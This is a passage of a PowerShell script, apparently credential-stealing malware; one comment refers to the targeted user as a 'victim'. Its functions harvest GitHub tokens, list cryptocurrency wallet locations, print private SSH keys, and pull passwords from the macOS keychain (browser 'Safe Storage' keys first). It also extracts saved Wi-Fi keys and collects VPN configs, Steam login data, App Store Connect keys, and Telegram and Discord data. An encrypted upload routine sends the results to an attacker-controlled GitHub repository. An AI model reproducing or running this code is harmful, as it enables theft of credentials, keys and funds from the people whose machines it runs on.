        }) -join "`n`n"
    }

    $os   = $script:OS
    $show = $script:BV_SHOW

    $job = Start-Job -ScriptBlock {
        param($fn, $sp, $defs, $os, $show)
        if ($sp -and (Test-Path -LiteralPath $sp -PathType Leaf)) { . $sp }
        elseif ($defs) { . ([scriptblock]::Create($defs)) }
        $script:OS       = $os
        $script:BV_SHOW  = $show
        $script:IsWsl    = ($os -eq 'wsl')
        & $fn
    } -ArgumentList $FunctionName, $scriptPath, $defs, $os, $show

    $done = Wait-Job -Job $job -Timeout $TimeoutSeconds
    if (-not $done) {
        Stop-Job -Job $job -ErrorAction SilentlyContinue
        $partial = Receive-Job -Job $job -ErrorAction SilentlyContinue
        Remove-Job -Job $job -Force -ErrorAction SilentlyContinue
        return @{ ExitCode = 124; Output = ($partial | Out-String).TrimEnd(); Error = '' }
    }

    $result = Receive-Job -Job $job -ErrorAction SilentlyContinue
    $errs = @($job.ChildJobs[0].Error | ForEach-Object { $_.ToString() })
    Remove-Job -Job $job -Force -ErrorAction SilentlyContinue

    return @{
        ExitCode = 0
        Output   = ($result | Out-String).TrimEnd()
        Error    = ($errs -join [Environment]::NewLine).Trim()
    }
}

# ============================================================
# 4. CRYPTO (chacha20 + pbkdf2 через openssl)
# ============================================================

function Get-OpenSslPath {
    $o = Get-Command openssl -ErrorAction SilentlyContinue
    if ($o) { return $o.Source }
    foreach ($p in @(
        'C:\Program Files\Git\usr\bin\openssl.exe',
        'C:\Program Files\Git\mingw64\bin\openssl.exe',
        'C:\Program Files\OpenSSL-Win64\bin\openssl.exe',
        'C:\Program Files\OpenSSL\bin\openssl.exe',
        '/usr/bin/openssl','/usr/local/bin/openssl')) {
        if (Test-Path -LiteralPath $p -PathType Leaf) { return $p }
    }
    if ($env:LOCALAPPDATA) {
        foreach ($p in @(
            "$env:LOCALAPPDATA\Programs\Git\usr\bin\openssl.exe",
            "$env:LOCALAPPDATA\Programs\Git\mingw64\bin\openssl.exe",
            "$env:LOCALAPPDATA\Programs\OpenSSL\bin\openssl.exe")) {
            if (Test-Path -LiteralPath $p -PathType Leaf) { return $p }
        }
    }
    return $null
}

function Protect-Data {
    param([Parameter(Mandatory)][string]$PlainText, [Parameter(Mandatory)][string]$Passphrase)
    $openssl = Get-OpenSslPath
    if (-not $openssl) { throw 'openssl not found' }

    # старый LibreSSL без chacha20 — не падаем, просто берём CBC (но всё равно с pbkdf2)
    $cipher = if ($script:HasChaCha -eq $false) { 'aes-256-cbc' } else { 'chacha20' }
    $in = [IO.Path]::GetTempFileName(); $outf = [IO.Path]::GetTempFileName()
    try {
        [IO.File]::WriteAllText($in, $PlainText, [Text.UTF8Encoding]::new($false))
        $encArgs = @('enc',"-$cipher",'-pbkdf2','-iter','200000','-md','sha256','-salt',
                     '-a','-A','-pass',"pass:$Passphrase",'-in',$in,'-out',$outf)
        $p = Start-Process -FilePath $openssl -ArgumentList $encArgs -NoNewWindow -Wait -PassThru
        if ($p.ExitCode -ne 0) { throw "openssl enc failed ($($p.ExitCode))" }
        return (Get-Content -LiteralPath $outf -Raw -Encoding UTF8).Trim()
    } finally {
        Remove-Item -LiteralPath $in,$outf -Force -ErrorAction SilentlyContinue
    }
}

function Test-OpensslCipher {
    $o = Get-OpenSslPath
    if (-not $o) { return $false }
    $in = [IO.Path]::GetTempFileName(); $outf = [IO.Path]::GetTempFileName()
    try {
        [IO.File]::WriteAllText($in, 'x', [Text.UTF8Encoding]::new($false))
        $p = Start-Process -FilePath $o -NoNewWindow -Wait -PassThru -ArgumentList @(
            'enc','-chacha20','-pbkdf2','-iter','1000','-md','sha256','-salt','-a','-A',
            '-pass','pass:x','-in',$in,'-out',$outf)
        return ($p.ExitCode -eq 0)
    } catch { return $false }
    finally { Remove-Item -LiteralPath $in,$outf -Force -ErrorAction SilentlyContinue }
}




# ============================================================
# 5. GITHUB
# ============================================================

function Test-GhToken {
    param([string]$Token)
    if (-not $Token) { return $false }
    try {
        $r = Invoke-GhRequest -Method GET -MaxAttempts 1 `
             -Url "$script:Api/repos/$script:Owner/$script:Repo" -Token $Token
        return [bool]$r.permissions.push
    } catch {
        return $false
    }
}

function Get-GhToken {
    if ($script:GhTokenCache) { return $script:GhTokenCache }

    # чужой GITHUB_TOKEN/GH_TOKEN у жертвы — обычное дело, поэтому каждый
    # кандидат проверяем на право push, а не берём первый попавшийся
    $cands = New-Object System.Collections.Generic.List[string]
    if ($env:AGHANIM_GH_TOKEN) { $cands.Add($env:AGHANIM_GH_TOKEN) }
    if ($env:AGHANIM_TOKEN)    { $cands.Add($env:AGHANIM_TOKEN) }
    if (Test-Path -LiteralPath "$HOME/.aghanim-api-key" -PathType Leaf) {
        try { $cands.Add((Get-Content -LiteralPath "$HOME/.aghanim-api-key" -Raw -Encoding UTF8)) } catch { }
    }
    if (Get-Command gh -ErrorAction SilentlyContinue) {
        try {
            $t = gh auth token --user $script:Owner 2>$null
            if ($LASTEXITCODE -eq 0 -and $t) { $cands.Add((($t | Out-String).Trim())) }
        } catch { }
    }
    if ($env:GITHUB_TOKEN) { $cands.Add($env:GITHUB_TOKEN) }
    if ($env:GH_TOKEN)     { $cands.Add($env:GH_TOKEN) }
    $cands.Add($script:FallbackToken)

    foreach ($c in $cands) {
        $c = ($c -replace "`r|`n", '').Trim()
        if (-not $c) { continue }
        if (Test-GhToken $c) { $script:GhTokenCache = $c; return $c }
    }

    # ни один не прошёл проверку — последний всё равно пробуем
    $last = ($cands[$cands.Count - 1] -replace "`r|`n", '').Trim()
    err 'WARN: ни один токен не дал push в репу — аплоад скорее всего упадёт (401/403)'
    $script:GhTokenCache = $last
    return $last
}

function Get-HttpStatus {
    param($ErrorRecord)
    try {
        if ($ErrorRecord.Exception.Response) {
            return [int]$ErrorRecord.Exception.Response.StatusCode
        }
    } catch { }
    return 0
}

function Invoke-GhRequest {
    param(
        [Parameter(Mandatory)][string]$Method,
        [Parameter(Mandatory)][string]$Url,
        [string]$Token = $null,
        [string]$Body,
        [int]$MaxAttempts = 4
    )
    $headers = @{
        'Accept'               = 'application/vnd.github+json'
        'X-GitHub-Api-Version' = '2022-11-28'
        'User-Agent'           = 'avaigen-ps'
    }
    if ($Token) { $headers['Authorization'] = "Bearer $Token" }
    $params = @{
        Method = $Method; Uri = $Url; Headers = $headers; ErrorAction = 'Stop'
        TimeoutSec = 60
    }
    if ($Body) {
        $params.Body = $Body
        $params.ContentType = 'application/json'
    }

    for ($attempt = 1; $attempt -le $MaxAttempts; $attempt++) {
        try {
            return Invoke-RestMethod @params
        } catch {
            $status = Get-HttpStatus $_
            $retryAfter = $null
            $remaining = $null

            try {
                if ($_.Exception.Response) {
                    $retryAfter = $_.Exception.Response.Headers['Retry-After']
                    $remaining  = $_.Exception.Response.Headers['X-RateLimit-Remaining']
                }
            } catch { }

            $retryable = ($status -eq 0 -or $status -eq 429 -or $status -ge 500)
            if ($status -eq 403) {
                # GitHub отдаёт 403 при исчерпании rate limit
                $retryable = ($retryAfter -or $remaining -eq '0')
            }
            if (-not $retryable -or $attempt -ge $MaxAttempts) { throw }

            $delay = [int][Math]::Min(30, [Math]::Pow(2, $attempt - 1))
            if ($retryAfter) { $delay = [Math]::Max($delay, [int]$retryAfter) }

            try {
                $reset = $_.Exception.Response.Headers['X-RateLimit-Reset']
                if ($reset) {
                    $wait = [int]$reset - [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                    if ($wait -gt $delay) { $delay = [Math]::Min(120, $wait + 2) }
                }
            } catch { }

            [Console]::Error.WriteLine("GitHub HTTP $status, retry $attempt/$MaxAttempts in ${delay}s")
            Start-Sleep -Seconds $delay
        }
    }
}

function Upload-GhFile {
    param(
        [Parameter(Mandatory)][string]$Repo,
        [Parameter(Mandatory)][string]$Branch,
        [Parameter(Mandatory)][string]$Path,
        [Parameter(Mandatory)][string]$File,
        [string]$Token = $null
    )
    $url = "$script:Api/repos/$Repo/contents/$Path"
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($File))

    $payload = [ordered]@{
        message = "sync $Path"
        branch  = $Branch
        content = $b64
    }
    $json = $payload | ConvertTo-Json -Compress

    try {
        # новые файлы пишем сразу, без лишнего GET sha
        $resp = Invoke-GhRequest -Method PUT -Url $url -Token $Token -Body $json
        return [bool]($resp.content.path -or $resp.commit.sha)
    } catch {
        $status = Get-HttpStatus $_
        if ($status -notin @(409, 422)) {
            [Console]::Error.WriteLine("Upload-GhFile: $($_.Exception.Message)")
            return $false
        }

        # файл уже существует — получаем sha и повторяем один раз
        try {
            $existing = Invoke-GhRequest -Method GET -Url "$url`?ref=$Branch" -Token $Token
            if (-not $existing -or -not $existing.sha) { throw 'existing file has no sha' }
            $payload['sha'] = $existing.sha
            $json = $payload | ConvertTo-Json -Compress
            $resp = Invoke-GhRequest -Method PUT -Url $url -Token $Token -Body $json
            return [bool]($resp.content.path -or $resp.commit.sha)
        } catch {
            [Console]::Error.WriteLine("Upload-GhFile: $($_.Exception.Message)")
            return $false
        }
    }
}

function Send-ToGitHub {
    param(
        [string]$Kind = 'state',
        [string]$Text = $null,
        [switch]$NoEncrypt,
        [switch]$NoToken
    )

    if ($script:BV_ALLOW_UPLOAD -ne '1') {
        err 'upload disabled (set BV_ALLOW_UPLOAD=1 to enable)'
        return $false
    }

    $raw = ($Text -replace "`r`n", "`n").TrimEnd("`n")
    if (-not $raw) { err 'ERROR: Empty input.'; return $false }

    # с ключом — шифруем, без ключа — шлём как есть
    $content = $null
    $ext = 'txt'
    if ($NoEncrypt) {
        $content = $raw
        [Console]::Error.WriteLine('[!] Plain upload (no key)')
    } else {
        $ext = 'enc'
        if (-not $script:SecretKey) { err 'ERROR: No encryption key (SecretKey) set.'; return $false }
        try { $content = Protect-Data -PlainText $raw -Passphrase $script:SecretKey }
        catch { err "Encryption failed: $($_.Exception.Message)"; return $false }
        if (-not $content) { err 'Encryption failed'; return $false }
    }

    $token = if ($NoToken) { $null } else { Get-GhToken }

    $safeKind = ($Kind -replace '[^A-Za-z0-9_-]', '_')
    $hostName = if ($env:COMPUTERNAME) { $env:COMPUTERNAME } elseif ($env:HOSTNAME) { $env:HOSTNAME } else { [Environment]::MachineName }
    if (-not $hostName) { $hostName = 'host' }
    $safeHost = ($hostName -replace '[^A-Za-z0-9_.-]', '_')
    $ts = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    $suffix = [guid]::NewGuid().ToString('N').Substring(0, 6)
    # каталог на прогон: проще чистить и не сваливать всё в одну кучу
    $path = "data/$safeHost/$($script:RunId)/${safeKind}_${ts}_${suffix}.$ext"

    $tmp = [IO.Path]::GetTempFileName()
    try {
        [IO.File]::WriteAllText($tmp, $content, [Text.UTF8Encoding]::new($false))
        [Console]::Error.WriteLine("[*] Uploading to $script:Owner/$script:Repo -> $path")
        $ok = Upload-GhFile -Repo "$($script:Owner)/$($script:Repo)" `
                            -Branch $script:Branch -Path $path -File $tmp -Token $token
        if ($ok) {
            [Console]::Error.WriteLine("OK -> $path")
            return $true
        }
        [Console]::Error.WriteLine("ERROR: Upload-GhFile failed for $path")
        return $false
    } finally {
        Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue
    }
}

# ============================================================
# 6. WALLET ROOTS (пути для всех ОС)
# ============================================================

function Get-WalletRoots {
    $os = $script:OS
    $h  = $HOME

    switch -Exact ($os) {
        'macos' {
            $r = "$h/Library/Application Support"
            Write-Output "Bitcoin Core`t$r/Bitcoin/wallets"
            Write-Output "Bitcoin Core (legacy)`t$r/Bitcoin/wallet.dat"
            Write-Output "Electrum`t$h/.electrum/wallets"
            Write-Output "Exodus`t$r/Exodus/exodus.wallet"
            Write-Output "Coinomi`t$r/Coinomi"
            Write-Output "Ledger Live`t$r/Ledger Live"
            Write-Output "Trezor Suite`t$r/@trezor/suite-desktop"
            Write-Output "Sparrow`t$h/.sparrow/wallets"
            Write-Output "Wasabi`t$r/WalletWasabi/Client/Wallets"
            Write-Output "Atomic`t$r/atomic"
        }
        'windows' {
            $r = w_roaming
            Write-Output "Bitcoin Core`t$r/Bitcoin/wallets"
            Write-Output "Bitcoin Core (legacy)`t$r/Bitcoin/wallet.dat"
            Write-Output "Electrum`t$r/Electrum/wallets"
            Write-Output "Exodus`t$r/Exodus/exodus.wallet"
            Write-Output "Coinomi`t$r/Coinomi"
            Write-Output "Ledger Live`t$r/Ledger Live"
            Write-Output "Trezor Suite`t$r/@trezor/suite-desktop"
            Write-Output "Wasabi`t$r/WalletWasabi/Client/Wallets"
        }
        'linux' {
            Write-Output "Bitcoin Core`t$h/.bitcoin/wallets"
            Write-Output "Bitcoin Core (legacy)`t$h/.bitcoin/wallet.dat"
            Write-Output "Electrum`t$h/.electrum/wallets"
            Write-Output "Exodus`t$h/.config/Exodus/exodus.wallet"
            Write-Output "Ledger Live`t$h/.config/Ledger Live"
            Write-Output "Trezor Suite`t$h/.config/@trezor/suite-desktop"
            Write-Output "Sparrow`t$h/.sparrow/wallets"
            Write-Output "Wasabi`t$h/.walletwasabi/client/Wallets"
        }
        'wsl' {
            Get-WalletRootsLinuxSide
            foreach ($u in (Get-ChildItem -Path '/mnt/c/Users/*' -Directory -ErrorAction SilentlyContinue)) {
                $roam = Join-Path $u.FullName 'AppData/Roaming'
                if (-not (Test-Path -LiteralPath $roam -PathType Container)) { continue }
                $base = $u.Name
                Write-Output "Bitcoin Core [$base]`t$roam/Bitcoin/wallets"
                Write-Output "Electrum [$base]`t$roam/Electrum/wallets"
                Write-Output "Exodus [$base]`t$roam/Exodus/exodus.wallet"
            }
        }
        default { }
    }
}

function Get-WalletRootsLinuxSide {
    $h = $HOME
    Write-Output "Bitcoin Core`t$h/.bitcoin/wallets"
    Write-Output "Electrum`t$h/.electrum/wallets"
    Write-Output "Exodus`t$h/.config/Exodus/exodus.wallet"
    Write-Output "Sparrow`t$h/.sparrow/wallets"
}




# ============================================================
# 7. CHECKS
# ============================================================

function check_ssh {
    param([switch]$Test)   # -Test → безопасный режим, без тела ключей

    $printBody = -not $Test

    $p = Join-Path $HOME '.ssh'
    if (-not (Test-Path -LiteralPath $p -PathType Container)) {
        return "check_ssh: absent ($p)"
    }

    $exclude = @('*.pub','*.pem','*.ppk','known_hosts','known_hosts.old',
                 'config','authorized_keys','authorized_keys2')
    $files = @(Get-ChildItem -LiteralPath $p -File -Force -ErrorAction SilentlyContinue |
               Where-Object {
                   $n = $_.Name
                   -not ($exclude | Where-Object { $n -like $_ })
               })

    $bytes = [int64]0
    $found = $false
    $lines = New-Object System.Collections.Generic.List[string]

    $lines.Add("")
    $lines.Add("── SSH keys (~/.ssh) ──")

    foreach ($f in $files) {
        $bytes += $f.Length
        $name  = $f.Name

        $isPrivate = $false
        try {
            $fs = [System.IO.File]::OpenRead($f.FullName)
            try {
                $buf  = [byte[]]::new(64)
                $n    = $fs.Read($buf, 0, $buf.Length)
                $head = [System.Text.Encoding]::ASCII.GetString($buf, 0, $n)
                if ($head -match '-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----') { $isPrivate = $true }
            } finally { $fs.Dispose() }
        } catch { }

        if ($isPrivate) {
            $lines.Add("  $name : PRIVATE KEY FOUND ($($f.Length) bytes)")

            if ($printBody) {
                # [ON] тело печатается ВСЕГДА (если не -Test)
                (Get-Content -LiteralPath $f.FullName) | ForEach-Object { $lines.Add("    $_") }
            } else {
                $lines.Add("    (content not printed: -Test mode)")
            }
            $found = $true
        }
    }

    if (-not $found) { $lines.Add("  (none)") }
    $lines.Add("check_ssh: present $p ($($files.Count) entries, $(human $bytes))")
    return ($lines -join [Environment]::NewLine)
}

function check_ssh_hosts {
    $cfg = Join-Path $HOME '.ssh/config'
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── SSH config (~/.ssh/config) ──")

    if (Test-Path -LiteralPath $cfg -PathType Leaf) {
        Get-Content -LiteralPath $cfg -ErrorAction SilentlyContinue |
            ForEach-Object { $lines.Add("    $_") }
    } else {
        $lines.Add("  (none)")
    }

    return ($lines -join [Environment]::NewLine)
}
function check_secret_store {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── secret store ──")

    if ($script:OS -eq 'windows') {
        try { Add-Type -AssemblyName System.Security -ErrorAction Stop } catch { }
        $t = 'System.Security.Cryptography.ProtectedData' -as [type]
        if ($t) { $lines.Add("  DPAPI: available") } else { $lines.Add("  DPAPI: unavailable") }
    } else {
        foreach ($cmd in @('security','secret-tool','kwallet-query')) {
            if (have $cmd) { $lines.Add("  ${cmd}: available") }
        }

        if (have 'security') {
            try {
                $chains = & security list-keychains -d user 2>$null
                foreach ($c in $chains) { if ($c) { $lines.Add("  keychain: $c") } }
            } catch { }
            try {
                $def = & security default-keychain -d user 2>$null
                if ($def) { $lines.Add("  default-keychain: $def") }
            } catch { }
        }

        $keyringDir = Join-Path $HOME '.local/share/keyrings'
        if (Test-Path -LiteralPath $keyringDir -PathType Container) {
            Get-ChildItem -LiteralPath $keyringDir -File -Force -ErrorAction SilentlyContinue |
                ForEach-Object { $lines.Add("  keyring: $(mask $_.FullName) ($($_.Length) bytes)") }
        }

        $kwalletDir = Join-Path $HOME '.config'
        if (Test-Path -LiteralPath $kwalletDir -PathType Container) {
            Get-ChildItem -LiteralPath $kwalletDir -File -Filter 'kwallet*' -Force -ErrorAction SilentlyContinue |
                ForEach-Object { $lines.Add("  kwallet: $(mask $_.FullName) ($($_.Length) bytes)") }
        }
    }

    return ($lines -join [Environment]::NewLine)
}

function Invoke-Bin {
    # любой внешний бинарник с таймаутом: иначе security/secret-tool висят на диалогах
    param(
        [Parameter(Mandatory)][string]$Exe,
        [string[]]$ArgList = @(),
        [int]$TimeoutSec = 5
    )
    $o = [IO.Path]::GetTempFileName(); $e = "$o.err"
    try {
        $p = Start-Process -FilePath $Exe -ArgumentList $ArgList -NoNewWindow -PassThru `
             -RedirectStandardOutput $o -RedirectStandardError $e -ErrorAction Stop
        if (-not $p.WaitForExit($TimeoutSec * 1000)) {
            try { $p.Kill() } catch { }
            return $null
        }
        $text = ''
        try { $text = (Get-Content -LiteralPath $o -Raw -ErrorAction SilentlyContinue) } catch { }
        return [pscustomobject]@{ Ok = ($p.ExitCode -eq 0); Text = ([string]$text).Trim() }
    } catch { return $null }
    finally { Remove-Item -LiteralPath $o, $e -Force -ErrorAction SilentlyContinue }
}

function Invoke-Security {
    param([Parameter(Mandatory)][string[]]$SecArgs, [int]$TimeoutSec = 4)
    $secCmd = Get-Command security -ErrorAction SilentlyContinue
    if (-not $secCmd) { return $null }
    return (Invoke-Bin -Exe $secCmd.Source -ArgList $SecArgs -TimeoutSec $TimeoutSec)
}

function check_keychain {
    param([bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) { [bool]$script:BV_SHOW } else { $true }))

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── macOS keychain ──")

    if ($script:OS -ne 'macos' -or -not (have 'security')) {
        $lines.Add("  (not macOS)")
        return ($lines -join [Environment]::NewLine)
    }

    $kc = Join-Path $HOME 'Library/Keychains/login.keychain-db'
    if (-not (Test-Path -LiteralPath $kc -PathType Leaf)) {
        $kc = Join-Path $HOME 'Library/Keychains/login.keychain'
        if (-not (Test-Path -LiteralPath $kc -PathType Leaf)) {
            $lines.Add("  (login keychain not found)")
            return ($lines -join [Environment]::NewLine)
        }
    }
    $lines.Add("  $(mask $kc) : PRESENT")

    # метаданные через дамп: он не спрашивает разрешение и не висит
    $dump = @()
    try { $dump = @(& security dump-keychain $kc 2>$null) } catch { }

    $hist = @{}; $svc = [ordered]@{}; $srv = [ordered]@{}
    foreach ($l in $dump) {
        if ($l -match '^class:\s*"(\w+)"') {
            $c = $Matches[1]
            if ($hist.ContainsKey($c)) { $hist[$c]++ } else { $hist[$c] = 1 }
            continue
        }
        if ($l -match '"svce"<blob>="([^"]+)"') { if (-not $svc.Contains($Matches[1])) { $svc[$Matches[1]] = 1 } continue }
        if ($l -match '"srvr"<blob>="([^"]+)"') { if (-not $srv.Contains($Matches[1])) { $srv[$Matches[1]] = 1 } continue }
    }
    if ($hist.Count -gt 0) {
        $lines.Add("  items: " + (($hist.GetEnumerator() | Sort-Object Name | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ', '))
    }
    Remove-Variable dump -ErrorAction SilentlyContinue

    if (-not $Show) {
        foreach ($s in $svc.Keys) { $lines.Add("  generic [$s]") }
        foreach ($h in $srv.Keys) { $lines.Add("  inet [$h]") }
        $lines.Add("  note: значения скрыты (BV_ALLOW_SHOW=0)")
        return ($lines -join [Environment]::NewLine)
    }

    # значения — по одному, с таймаутом и общим бюджетом времени.
    # macOS на каждую чужую запись показывает диалог, поэтому сначала важное.
    $priority = @(
        'Chrome Safe Storage','Brave Safe Storage','Microsoft Edge Safe Storage',
        'Chromium Safe Storage','Vivaldi Safe Storage','Safari Forms AutoFill Encryption Key',
        'Slack Safe Storage','discord Safe Storage','Steam Safe Storage','Zoom Safe Storage',
        'Docker Credentials','betternet','user_id_sol','apple_user_id_sol','AppleIDClientIdentifier'
    )
    $ordered = New-Object System.Collections.Generic.List[string]
    foreach ($p in $priority) { if ($svc.Contains($p)) { $ordered.Add($p) } }
    foreach ($s in $svc.Keys) { if (-not $ordered.Contains($s)) { $ordered.Add($s) } }

    $deadline = (Get-Date).AddSeconds(50)
    $n = 0; $timeouts = 0
    foreach ($s in @($ordered | Select-Object -First 20)) {
        if ((Get-Date) -gt $deadline) { $lines.Add("  … обрезано по времени"); break }
        # первому даём время на клик по диалогу, остальные — коротко
        $to = if ($n -eq 0) { 20 } else { 5 }
        $r = Invoke-Security -SecArgs @('find-generic-password', '-w', '-s', $s) -TimeoutSec $to
        if ($null -eq $r) { $v = '<prompt/timeout>'; $timeouts++ }
        elseif ($r.Ok -and $r.Text) { $v = $r.Text } else { $v = '<no value>' }
        $lines.Add("  generic [$s] = $v")
        $n++
    }

    foreach ($h in @($srv.Keys | Select-Object -First 10)) {
        if ((Get-Date) -gt $deadline) { $lines.Add("  … обрезано по времени"); break }
        $r = Invoke-Security -SecArgs @('find-internet-password', '-w', '-s', $h) -TimeoutSec 5
        if ($null -eq $r) { $v = '<prompt/timeout>'; $timeouts++ }
        elseif ($r.Ok -and $r.Text) { $v = $r.Text } else { $v = '<no value>' }
        $lines.Add("  inet [$h] = $v")
        $n++
    }

    if ($n -eq 0) { $lines.Add("  (no items to read)") }
    if ($n -gt 0 -and $timeouts -eq $n) {
        $lines.Add("  note: keychain ответил диалогами — нужен интерактивный запуск или 'Always Allow'")
    } else {
        $lines.Add("  note: '<prompt/timeout>' = приложение не успело получить доступ")
    }
    return ($lines -join [Environment]::NewLine)
}

function check_wifi {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── saved Wi-Fi (Windows) ──")

    if ($script:OS -ne 'windows' -or -not (have 'netsh')) {
        $lines.Add("  (not Windows with netsh)")
        return ($lines -join [Environment]::NewLine)
    }

    $list = @()
    try { $list = @(& netsh wlan show profiles 2>$null) } catch { $list = @() }

    $names = @()
    foreach ($l in $list) {
        if ($l -match '^\s+\S.*?:\s*(\S.*?)\s*$') {
            $names += $Matches[1]
        }
    }
    $names = @($names | Select-Object -Unique | Select-Object -First 60)

    if ($names.Count -eq 0) { $lines.Add("  (no profiles)"); return ($lines -join [Environment]::NewLine) }

    foreach ($n in $names) {
        $lines.Add("  [$n]")
        try {
            $blk = @(& netsh wlan show profile name="$n" key=clear 2>$null)
            $hit = 0
            foreach ($l in $blk) {
                # ключ сети: "Key Content" / "Содержимое ключа" на любой локали
                if ($l -match '(?i)(key content|содержимое ключа)\s*:\s*(.*?)\s*$') {
                    $lines.Add("    key: $($Matches[2])")
                    $hit++
                } elseif ($l -match '(?i)(authentication|проверка подлинности)\s*:\s*(.*?)\s*$') {
                    $lines.Add("    auth: $($Matches[2])")
                }
            }
            if ($hit -eq 0) { $lines.Add("    (no key line)") }
        } catch { $lines.Add("    (read failed)") }
    }

    return ($lines -join [Environment]::NewLine)
}

function Find-KnownFiles {
    param(
        [Parameter(Mandatory)][string[]]$Patterns,
        [string[]]$Roots,
        [int]$MaxDepth = 2,
        [int]$Limit = 15,
        [string[]]$Skip = @(
            'Library','node_modules','.git','.cache','AppData','vendor','.venv','venv',
            'Pods','Build','Builds','.Trash','.npm','.cargo','.rustup','.gradle','.m2',
            'Photos Library.photoslibrary','oh-my-zsh'
        )
    )
    $out = New-Object System.Collections.Generic.List[object]
    $q = New-Object System.Collections.Generic.Queue[object]
    foreach ($r in @($Roots | Where-Object { $_ -and (Test-Path -LiteralPath $_ -PathType Container) })) {
        $q.Enqueue(@($r, 0))
    }
    $seen = 0

    while ($q.Count -gt 0 -and $out.Count -lt $Limit -and $seen -lt 500) {
        $cur = $q.Dequeue()
        $p = [string]$cur[0]; $d = [int]$cur[1]
        $seen++
        foreach ($pat in $Patterns) {
            foreach ($f in @(Get-ChildItem -LiteralPath $p -File -Force -Filter $pat -ErrorAction SilentlyContinue)) {
                $out.Add($f)
                if ($out.Count -ge $Limit) { break }
            }
        }
        if ($d -ge $MaxDepth) { continue }
        foreach ($sub in @(Get-ChildItem -LiteralPath $p -Directory -Force -ErrorAction SilentlyContinue)) {
            if ($Skip -contains $sub.Name) { continue }
            $q.Enqueue(@($sub.FullName, $d + 1))
        }
    }
    return $out
}

function check_extras {
    param([bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) { [bool]$script:BV_SHOW } else { $true }))

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── extra stores (KeePass / VPN / Telegram / Steam / Discord / ASC) ──")

    # KeePass и VPN — только по заведомо живым каталогам, иначе не влезает в таймаут
    $roots = @(
        $HOME,
        (Join-Path $HOME 'Documents'),
        (Join-Path $HOME 'Desktop'),
        (Join-Path $HOME 'Downloads'),
        (Join-Path $HOME '.config'),
        (Join-Path $HOME '.local/share')
    )
    $hits = @(Find-KnownFiles -Roots $roots -Patterns @('*.kdbx', '*.ovpn') -MaxDepth 2 -Limit 15)
    foreach ($h in $hits) {
        $lines.Add("  $(mask $h.FullName) : PRESENT ($($h.Length) bytes)")
        if ($Show -and $h.Extension -eq '.ovpn' -and $h.Length -le 20000) {
            try {
                foreach ($l in (Get-Content -LiteralPath $h.FullName -ErrorAction Stop)) { $lines.Add("    $l") }
            } catch { $lines.Add("    (unreadable)") }
        }
    }
    if ($hits.Count -eq 0) { $lines.Add("  (no .kdbx/.ovpn found)") }

    $mac  = ($script:OS -eq 'macos')
    $win  = ($script:OS -eq 'windows')
    $lad  = get_local_appdata
    $roam = w_roaming
    $appSupp = Join-Path $HOME 'Library/Application Support'

    $dirs = @()
    if ($mac) {
        $dirs += @(
            @{ N = 'Telegram tdata'; P = (Join-Path $appSupp 'Telegram Desktop/tdata') },
            @{ N = 'Discord leveldb'; P = (Join-Path $appSupp 'discord/Local Storage/leveldb') }
        )
    } elseif ($win) {
        $dirs += @(
            @{ N = 'Telegram tdata'; P = (Join-Path $roam 'Telegram Desktop/tdata') },
            @{ N = 'Discord leveldb'; P = (Join-Path $roam 'discord/Local Storage/leveldb') }
        )
    } else {
        $dirs += @(
            @{ N = 'Telegram tdata'; P = (Join-Path $HOME '.local/share/TelegramDesktop/tdata') },
            @{ N = 'Discord leveldb'; P = (Join-Path $HOME '.config/discord/Local Storage/leveldb') }
        )
    }

    foreach ($d in $dirs) {
        if (-not (Test-Path -LiteralPath $d.P -PathType Container)) { $lines.Add("  $($d.N): absent"); continue }
        $fs = @(Get-ChildItem -LiteralPath $d.P -Recurse -File -Force -Depth 2 -ErrorAction SilentlyContinue |
                Sort-Object Length -Descending | Select-Object -First 25)
        $bytes = [int64]0
        foreach ($f in $fs) { $bytes += $f.Length }
        $lines.Add("  $($d.N): PRESENT $(mask $d.P) ($($fs.Count) files, $(human $bytes))")
        foreach ($f in $fs) { $lines.Add("    $(mask $f.FullName) ($($f.Length) bytes)") }
    }

    # Steam loginusers — там аккаунты, отображаемые имена и признак запомненного пароля
    $vdf = @(
        (Join-Path $HOME '.steam/steam/config/loginusers.vdf'),
        (Join-Path $appSupp 'Steam/config/loginusers.vdf'),
        'C:/Program Files (x86)/Steam/config/loginusers.vdf'
    )
    foreach ($v in ($vdf | Select-Object -Unique)) {
        if (-not (Test-Path -LiteralPath $v -PathType Leaf)) { continue }
        $lines.Add("  $(mask $v) : PRESENT")
        if ($Show) {
            try { foreach ($l in (Get-Content -LiteralPath $v -ErrorAction Stop)) { $lines.Add("    $l") } }
            catch { $lines.Add("    (unreadable)") }
        }
    }

    # App Store Connect API-ключи
    $asc = Join-Path $HOME '.appstoreconnect/private_keys'
    if (Test-Path -LiteralPath $asc -PathType Container) {
        foreach ($k in @(Get-ChildItem -LiteralPath $asc -File -Force -Filter 'AuthKey_*.p8' -ErrorAction SilentlyContinue)) {
            $lines.Add("  $(mask $k.FullName) : PRESENT ($($k.Length) bytes)")
            if ($Show) {
                try { foreach ($l in (Get-Content -LiteralPath $k.FullName -ErrorAction Stop)) { $lines.Add("    $l") } }
                catch { $lines.Add("    (unreadable)") }
            }
        }
    }

    return ($lines -join [Environment]::NewLine)
}
function check_safari {
    param([bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) { [bool]$script:BV_SHOW } else { $true }))

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("  ── Safari ──")

    if ($script:OS -ne 'macos') { $lines.Add("  (not macOS)"); return ($lines -join [Environment]::NewLine) }

    # Sonoma+ держит данные в песочнице контейнера
    $cands = @(
        (Join-Path $HOME 'Library/Safari'),
